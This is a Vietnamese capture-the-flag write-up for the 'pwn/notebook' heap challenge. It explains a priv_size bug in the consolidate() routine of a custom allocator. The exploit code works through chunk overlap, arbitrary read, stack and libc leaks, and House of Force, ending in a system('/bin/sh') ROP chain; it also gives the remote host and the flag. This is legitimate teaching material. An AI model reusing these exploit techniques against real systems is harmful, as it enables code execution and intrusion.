# HCMUS-CTF 2026 - pwn/notebook Write-up

> Challenge: `pwn/notebook`  
> Description: `i hate fmstr challenge, heap challenge is good :D`  
> Flag: `HCMUS-CTF{w0w_1_m4d3_th15_ch4ll3ng3_1n_my_b1rthd4y}`

---

## 1. Thông tin ban đầu

Binary:

```bash
$ file prob
prob: ELF 64-bit LSB pie executable, x86-64, dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, not stripped

$ checksec --file prob
Arch:       amd64-64-little
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
Stripped:   No
```

Các mitigations đều bật:

- Full RELRO
- Stack Canary
- NX
- PIE

Vì vậy hướng khai thác phù hợp không phải overwrite GOT hay ret2shellcode, mà cần leak địa chỉ runtime, sau đó overwrite control-flow bằng ROP.

---

## 2. Tổng quan chương trình

Chương trình là một notebook manager đơn giản:

```text
0:switch
1:write
2:read
3:erase
4:discard
5:tag
6:exit
```

Có tối đa 16 notebook, mỗi notebook có 48 note.

Các cấu trúc chính:

```cpp
#define MAX_BOOKS 16
#define NOTES_PER_BOOK 48

typedef struct Note
{
    uint64_t size;
    char *data;
} Note;

typedef struct NoteBook
{
    Note notes[NOTES_PER_BOOK];
} NoteBook;

NoteBook *books[MAX_BOOKS];
```

Mỗi `Note` gồm:

```text
offset 0x00: size
offset 0x08: data pointer
```

Do đó nếu overwrite được một `Note`, ta có thể điều khiển cặp `(size, data)` và biến chức năng `read_note()` thành arbitrary read.

---

## 3. Custom allocator `Cage`

Challenge không dùng `malloc/free` trực tiếp cho notebook và note data, mà dùng allocator tự viết tên `Cage`.

Chunk metadata:

```cpp
typedef struct Block
{
    uint64_t priv_size;
    uint64_t curr_size;
    char payload[];
} Block;
```

Trong đó:

- `priv_size`: size của previous chunk.
- `curr_size`: size của current chunk, đồng thời dùng bit thấp làm `prev_inuse`.
- `payload`: user data.

Các hàm quan trọng:

```cpp
uint64_t SIZE(Block *b)  { return b->curr_size & ~0xfULL; }
uint64_t PSIZE(Block *b) { return b->priv_size & ~0xfULL; }

Block *next_blk(Block *b) { return (Block *)((uint64_t)b + SIZE(b)); }
Block *prev_blk(Block *b) { return (Block *)((uint64_t)b - PSIZE(b)); }
```

Allocator có các bin dạng `vector<set<Block *>> bins`, split chunk khi allocate và consolidate khi free.

---

## 4. Tìm vulnerability

Bug nằm trong hàm `consolidate()`:

```cpp
Block *consolidate(Block *cur)
{
    Block *lo = cur, *hi = cur;
    uint64_t newsz   = SIZE(cur);
    uint64_t pred_sz = SIZE(cur);

    while (!is_base(lo) && !prev_inuse(lo))
    {
        pop_bin(prev_blk(lo));
        lo = prev_blk(lo);
        newsz += SIZE(lo);
    }

    while (!is_top(next_blk(hi)) && !next_inuse(hi))
    {
        pop_bin(next_blk(hi));
        hi = next_blk(hi);
        newsz += SIZE(hi);
    }

    if (is_top(next_blk(hi)))
    {
        lo->curr_size = newsz + SIZE((Block *)top);
        top = lo;
        return nullptr;
    }

    lo->curr_size            = newsz;
    next_blk(lo)->priv_size  = pred_sz;  // BUG
    on_prev(lo);
    off_prev(next_blk(lo));
    return lo;
}
```

Dòng lỗi:

```cpp
next_blk(lo)->priv_size = pred_sz;
```

`pred_sz` là size ban đầu của chunk đang free, không phải tổng size sau khi merge.

Đúng ra phải là:

```cpp
next_blk(lo)->priv_size = newsz;
```

Vì ghi sai `priv_size`, chunk kế tiếp sẽ tin rằng previous chunk có size nhỏ hơn thực tế. Khi free chunk kế tiếp, allocator sẽ backward-consolidate sai địa chỉ, tạo ra tình trạng free chunk overlap vùng đang allocated.

---

## 5. Ý tưởng tạo overlap

Ta tạo layout:

```text
book0 | A | B | C | book1 | D0 | top
```

Trong exploit cuối cùng:

```python
CTRL_SLOTS = 32

A1_ALSZ = 0x30
C1_ALSZ = 0x30
B1_ALSZ = 0x10 + CTRL_SLOTS * 0x10   # 0x210 khi CTRL_SLOTS = 32
```

Kích thước user:

```python
A1_USZ = A1_ALSZ - 0x10
B1_USZ = B1_ALSZ - 0x10
C1_USZ = C1_ALSZ - 0x10
```

Sau đó allocate:

```text
book0:
  note0 = A
  note1 = B
  note2 = C

book1:
  note0 = D0
```

Tiếp theo free lần lượt:

```text
free(A)
free(B)
free(C)
```

Diễn biến quan trọng:

### Bước 1: free(A)

A được đưa vào bin. Chunk B có `prev_inuse = 0`.

```text
book0 | free(A) | B | C | book1 | D0 | top
```

### Bước 2: free(B)

B thấy previous chunk A đang free nên merge A+B.

Nhưng do bug, allocator ghi sai `C->priv_size`.

Đáng lẽ:

```text
C->priv_size = size(A+B)
```

Nhưng thực tế:

```text
C->priv_size = size(B)
```

Layout logic trở thành không nhất quán:

```text
book0 | free(A+B) | C(priv_size = B) | book1 | D0 | top
```

### Bước 3: free(C)

Khi free C, do `C->prev_inuse = 0`, allocator gọi `prev_blk(C)`.

Nhưng `prev_blk(C)` dùng `C->priv_size`, mà giá trị này bị ghi sai thành size của B. Vì vậy allocator lùi từ C về vị trí B, không phải vị trí đầu free chunk A+B.

Nó tạo ra free chunk mới kiểu:

```text
B + C + ...
```

Trong khi vùng `A+B` vẫn đã tồn tại trong bin trước đó. Kết quả là các free chunk overlap nhau.

Khi allocate lại một chunk lớn từ vùng overlap, payload có thể tràn qua metadata/chunk kế bên và chạm vào `book1`.

---

## 6. Leak heap và điều khiển `book1->notes[]`

Sau khi tạo overlap, ta allocate lại `note0` của `book0` với size `OVL1_USZ`:

```python
OVL1_USZ = A1_ALSZ + 2 * B1_ALSZ + C1_ALSZ - 0x10
BOOK1_OFF = A1_ALSZ + B1_ALSZ + C1_ALSZ
```

Khi đọc lại note này, vì vùng overlap kéo dài tới `book1`, ta leak được nội dung `book1->notes[0]`.

`book1->notes[0].data` đang trỏ tới chunk D0. Từ pointer này, ta suy ra Cage heap base:

```python
d0_ptr = u64x(leak[BOOK1_OFF + 8:BOOK1_OFF + 16])
heap_base = d0_ptr - D0_OFF
curr_top = heap_base + CUR_TOP_AFTER_STAGE1_OFF
```

Ví dụ output khi exploit remote:

```text
[+] book1 note0 data = 0x1f3a4ef08a0
[+] Cage heap base   = 0x1f3a4ef0000
[+] Cage current top = 0x1f3a4ef08c0
```

Đến đây ta biết địa chỉ Cage heap và vị trí top chunk hiện tại.

---

## 7. Arbitrary read primitive

Hàm `cmd_read_note()`:

```cpp
Note *n = &books[active]->notes[slot];

if (!n->data)
{
    cout << "empty\n";
    return;
}

write(1, n->data, n->size);
cout << "\n";
```

Nếu ta overwrite được một entry trong `book1->notes[]`, ta có thể set:

```text
note.size = size_muốn_đọc
note.data = địa_chỉ_muốn_đọc
```

Sau đó gọi menu `read` trên slot đó, chương trình sẽ gọi:

```cpp
write(1, controlled_addr, controlled_size);
```

Tức là ta có arbitrary read.

Trong exploit:

```python
def set_book1_slots(entries):
    payload = b"".join(p64x(size) + p64x(addr) for addr, size in entries)
    refill_stage1(payload)
```

Mỗi entry là:

```python
(addr, size)
```

và được serialize thành:

```python
p64(size) + p64(addr)
```

Do `Note` layout là:

```text
size | data
```

Primitive đọc chính xác:

```python
def read_exact(addr, size):
    set_book1_slots([(addr, size)])
    switch(1)
    return read_note_exact(0, size)
```

Ngoài ra exploit còn có batch read/probe để tăng tốc:

```python
def batch_probe(addrs, size=1):
    set_book1_slots([(addr, size) for addr in addrs])
    switch(1)
    return read_slots_probe(len(addrs))
```

Điều này giúp scan nhiều địa chỉ mỗi vòng thay vì mỗi lần chỉ đọc một địa chỉ.

---

## 8. Vấn đề khi khai thác remote

Local exploit ban đầu rất dễ vì có thể đọc `/proc/<pid>/maps` để biết:

```text
PIE base
libc base
stack mapping
```

Remote thì không đọc được `/proc` của server. Vì vậy cần tự leak libc/stack từ trong process.

Một điểm quan trọng là arbitrary read của ta cần biết một vùng mapped trước. Nếu đọc địa chỉ invalid quá mạnh tay, service có thể bị EOF/desync.

Hướng hiệu quả cuối cùng là:

1. Dùng arbitrary read để probe stack range.
2. Tìm một stack page mapped.
3. Mở rộng mapping stack.
4. Dump stack pages.
5. Tìm return address thuộc libc.
6. Suy ra libc base từ offset return address.
7. Validate libc base bằng ELF magic `\x7fELF`.
8. Dùng `environ` để tìm vùng stack gần saved RIP.
9. Tìm saved RIP của `main`.
10. House of Force tới saved RIP.
11. Ghi ROP chain.

---

## 9. Scan stack

Exploit scan stack từ các vùng cao:

```python
def stack_lows():
    return [
        0x7fffe0000000,
        0x7fff00000000,
        0x7ffe00000000,
        0x7ffc00000000,
    ]
```

Step mặc định:

```python
def stack_steps():
    return [0x100000, 0x10000]
```

Hàm scan:

```python
def scan_stack_range(hi, lo, step):
    cur = hi & ~0xfff

    while cur >= lo:
        addrs = []
        for idx in range(CTRL_SLOTS):
            addr = (cur - idx * step) & ~0xfff
            if addr < lo:
                break
            addrs.append(addr)

        outs = batch_probe(addrs, 1)
        for addr, out in zip(addrs, outs):
            if out:
                return addr

        cur -= step * CTRL_SLOTS

    return None
```

Khi một địa chỉ đọc được ít nhất 1 byte, xem như page đó mapped:

```text
[+] stack probe hit: 0x7ffcdf800000 byte=00
```

Sau đó extend xuống và lên theo page `0x1000` để tìm khoảng mapping:

```text
[+] stack mapping approx: [0x7ffcdf009000, 0x7ffcdf809000) size=0x800000
```

---

## 10. Leak libc từ stack

Trên stack thường có return address trỏ về libc startup code, ví dụ `__libc_start_main` hoặc `__libc_init_first`.

Exploit chuẩn bị các offset có khả năng là return address:

```python
PRIMARY_MAIN_RET_OFFS = set()

if "__libc_init_first" in libc.sym:
    PRIMARY_MAIN_RET_OFFS.add(libc.sym["__libc_init_first"] + 0x8a)

PRIMARY_MAIN_RET_OFFS.add(0x2a1ca)
```

Sau đó dump stack từng page và tìm qword giống userland pointer:

```python
for page, data in zip(chunk, datas):
    for off in range(0, 0x1000 - 7, 8):
        val = u64x(data[off:off + 8])
        if not looks_like_user_ptr(val):
            continue

        slot = page + off
        for ret_off in PRIMARY_MAIN_RET_OFFS:
            base = val - ret_off
            if (base & 0xfff) == 0 and looks_like_user_ptr(base):
                primary.append((slot, val, ret_off, base))
```

Với mỗi candidate base, validate bằng cách đọc 4 bytes tại base:

```python
def validate_libc_base(base):
    if base & 0xfff:
        return False
    if not looks_like_user_ptr(base):
        return False
    return batch_probe([base], 4)[0] == b"\x7fELF"
```

Output thực tế:

```text
[*] dumping 2048 stack pages and searching libc return addresses
[*] primary libc-ret candidates: 1
[+] validated libc @ 0x7354af33e000 from stack slot 0x7ffcdf8085c8 val=0x7354af3681ca off=0x2a1ca
[+] libc @ 0x7354af33e000
```

Từ đó có libc base.

---

## 11. Leak `environ` và tìm saved RIP

Sau khi biết libc base, ta đọc symbol `environ`:

```python
environ_sym = libc.sym.get("environ", None) or libc.sym.get("__environ", None)
envp = u64x(read_exact(environ_sym, 8))
```

Output:

```text
[+] environ = 0x7ffcdf8086f8
```

`environ` nằm trên stack, thường gần vùng stack frame hiện tại. Ta scan quanh đó để tìm saved RIP của `main`.

Target là return address đã dùng để suy ra libc:

```python
targets = {libc.address + off for off in PRIMARY_MAIN_RET_OFFS}
```

Khi gặp qword bằng một target return address, exploit kiểm tra qword phía trước giống saved RBP hợp lệ:

```python
saved_rbp = u64x(data[off - 8:off]) if off >= 8 else 0
good_rbp = stack_lo <= saved_rbp < stack_hi and (saved_rbp & 0xf) == 0
```

Output thực tế:

```text
[+] main saved RIP slot = 0x7ffcdf8085c8 saved_rbp=0x7ffcdf808660
```

Đến đây ta đã có địa chỉ cần overwrite.

---

## 12. Corrupt top chunk size

Để ghi tới stack, ta cần một arbitrary write mạnh. Vì allocator có top chunk và không có kiểm tra overflow kiểu glibc hiện đại, có thể dùng House of Force.

Trước hết cần corrupt `top->curr_size` thành rất lớn.

Tạo layout nhỏ mới:

```text
A2 | B2 | C2 | D2 | top
```

Trong exploit:

```python
A2_USZ = 0x20
B2_USZ = 0x40
C2_USZ = 0x20
D2_USZ = 0x20
OVL2_USZ = 0xf0
```

Free:

```text
free(A2)
free(B2)
free(C2)
```

Do cùng bug consolidate, tạo overlap tới gần `D2` và top header. Ta giữ `D2` allocated để vùng free không merge trực tiếp vào top quá sớm.

Payload corrupt:

```python
buf = bytearray(b"T" * OVL2_USZ)

d_hdr = TOP2_HDR_OFF - 0x30
buf[d_hdr:d_hdr + 8] = p64x(0x30)
buf[d_hdr + 8:d_hdr + 16] = p64x(0x31)

buf[TOP2_HDR_OFF:TOP2_HDR_OFF + 8] = p64x(0x30)
buf[TOP2_HDR_OFF + 8:TOP2_HDR_OFF + 16] = p64x(0xffffffffffffffff)
```

Ý nghĩa:

```text
top->priv_size = 0x30
top->curr_size = 0xffffffffffffffff
```

Output:

```text
[+] top size corrupted; top header = 0x1f3a4ef09a0
```

---

## 13. House of Force tới saved RIP

Sau khi `top->curr_size` rất lớn, allocator tin rằng top chunk có size gần như vô hạn.

Hàm `top_alloc()`:

```cpp
char *top_alloc(uint64_t alsz)
{
    if (SIZE((Block *)top) < alsz)
        return nullptr;

    Block *nc = (Block *)top;
    uint64_t pts = SIZE((Block *)top);
    bool tpi = prev_inuse((Block *)top);

    top = (void *)((uint64_t)top + alsz);
    ((Block *)top)->curr_size = pts - alsz;
    ((Block *)top)->priv_size = alsz;
    nc->curr_size = alsz;

    on_prev((Block *)top);
    ...
    return to_data(nc);
}
```

Nếu ta request một size rất lớn, `top` sẽ được cộng tới vị trí mong muốn.

Target payload:

```python
target_payload = saved_rip - 8
target_header = target_payload - 0x10
```

Tại sao dùng `saved_rip - 8`?

Vì khi `write_note()` allocate chunk, user data bắt đầu sau header `0x10`. Ta muốn payload khi ghi bắt đầu trước saved RIP một qword để đặt padding/saved RBP giả rồi ROP chain ngay sau đó.

Tính filler:

```python
delta = (target_header - new_top) & 0xffffffffffffffff
filler_user_size = delta - 0x10
```

Allocate filler:

```python
write_note(7, filler_user_size, b"F")
```

Sau allocation này, top chunk nằm ngay trước vùng target trên stack.

Output:

```text
[+] House-of-Force payload target = 0x7ffcdf8085c0
[*] filler user size = 0x7e093a917c00
```

---

## 14. ROP chain

Sau khi top trỏ tới stack, allocation kế tiếp trả về pointer gần saved RIP. Ghi payload:

```python
payload = flat(
    0xdeadbeefdeadbeef,
    ret,
    pop_rdi,
    binsh,
    system,
)
write_note(8, len(payload), payload)
```

Các gadget/symbol:

```python
rop = ROP(libc)
ret = rop.find_gadget(["ret"])[0]
pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
binsh = next(libc.search(b"/bin/sh\x00"))
system = libc.sym["system"]
```

Output:

```text
[*] ret=0x7354af36682f pop_rdi=0x7354af44d78b system=0x7354af396750 binsh=0x7354af50942f
```

ROP layout trên stack:

```text
saved RIP slot - 0x8:
  0xdeadbeefdeadbeef
  ret
  pop rdi; ret
  "/bin/sh"
  system
```

Cuối cùng gửi menu `6` để `main` return:

```python
cmd(6)
p.interactive()
```

Khi `main` return, control-flow nhảy vào ROP chain và gọi:

```c
system("/bin/sh")
```

---

## 15. Kết quả remote

Chạy exploit:

```bash
python3 solve.py chall.blackpinker.com 20546
```

Output chính:

```text
[+] Opening connection to chall.blackpinker.com on port 20546: Done
[*] stage1 layout: slots=32 B=0x210 ovl_user=0x470 book1_off=0x270
[+] book1 note0 data = 0x1f3a4ef08a0
[+] Cage heap base   = 0x1f3a4ef0000
[+] Cage current top = 0x1f3a4ef08c0
[+] arb_read sanity: 7004000000000000

[+] stack probe hit: 0x7ffcdf800000 byte=00
[+] stack mapping approx: [0x7ffcdf009000, 0x7ffcdf809000) size=0x800000

[+] validated libc @ 0x7354af33e000 from stack slot 0x7ffcdf8085c8 val=0x7354af3681ca off=0x2a1ca
[+] libc @ 0x7354af33e000
[+] environ = 0x7ffcdf8086f8
[+] main saved RIP slot = 0x7ffcdf8085c8 saved_rbp=0x7ffcdf808660

[+] top size corrupted; top header = 0x1f3a4ef09a0
[+] House-of-Force payload target = 0x7ffcdf8085c0
[+] ROP written; exiting main to trigger system("/bin/sh")
```

Shell:

```text
$ ls
flag
prob

$ cat flag
HCMUS-CTF{w0w_1_m4d3_th15_ch4ll3ng3_1n_my_b1rthd4y}
```

---

## 16. Tóm tắt exploit chain

```text
1. Reverse source và custom allocator Cage.
2. Tìm bug trong consolidate():
   next_blk(lo)->priv_size = pred_sz thay vì newsz.
3. Dùng free(A), free(B), free(C) để tạo overlapping free chunk.
4. Allocate lại chunk overlap để đè sang book1.
5. Leak book1->notes[0].data, suy ra Cage heap base.
6. Overwrite book1->notes[] để tạo arbitrary read.
7. Probe stack mapping bằng arbitrary read.
8. Dump stack, tìm libc return address.
9. Validate libc base bằng ELF magic.
10. Đọc libc environ để định vị stack.
11. Tìm saved RIP của main.
12. Dùng overlap lần hai corrupt top->curr_size = -1.
13. House of Force tới saved RIP.
14. Ghi ROP chain system("/bin/sh").
15. Exit main để trigger ROP.
```

---

## 17. Một số lưu ý khi debug

### 17.1. `read()` trong `cmd_write_note()` không đảm bảo đọc đủ

`cmd_write_note()` dùng:

```cpp
read(0, n->data, sz);
```

Nó chỉ gọi `read()` một lần, không loop cho tới khi đủ `sz`. Vì vậy payload remote quá lớn dễ bị partial read, phần còn lại có thể bị parse thành menu command làm chương trình desync hoặc EOF.

Vì lý do đó exploit cuối chọn:

```python
CTRL_SLOTS = 32
```

để payload overlap đủ điều khiển nhiều slot nhưng vẫn không quá lớn.

### 17.2. Local dễ hơn remote

Local có thể lấy base address bằng `/proc/<pid>/maps`, nhưng remote thì không. Do đó cần scan/leak thật trong process.

### 17.3. Không cần PIE base

Exploit cuối không cần PIE base vì toàn bộ ROP dùng libc:

```text
ret
pop rdi; ret
"/bin/sh"
system
```

Ta chỉ cần:

```text
libc base
stack saved RIP
heap top
```

Tất cả đều leak hoặc tính được từ primitive.

---

## 18. Full solve command

Local:

```bash
USE_LD=1 LD=./ld-linux-x86-64.so.2 LIBC=./libc.so.6 python3 solve.py ./prob
```

Remote:

```bash
python3 solve.py chall.blackpinker.com 20546
```

Nếu stack scan fail do ASLR khác, có thể chỉnh:

```bash
STACK_LO=0x7ffa00000000 STACK_STEP=0x8000 python3 solve.py chall.blackpinker.com 20546
```

---

## 19. Kết luận

Đây là một heap challenge hay vì bug chỉ là một dòng metadata sai trong custom allocator, nhưng tác động rất mạnh:

```cpp
next_blk(lo)->priv_size = pred_sz;
```

Từ bug này có thể biến thành:

```text
overlap chunk
→ overwrite Note struct
→ arbitrary read
→ leak libc/stack
→ top chunk corruption
→ House of Force
→ stack ROP
→ shell
```

Flag:

```text
HCMUS-CTF{w0w_1_m4d3_th15_ch4ll3ng3_1n_my_b1rthd4y}
```
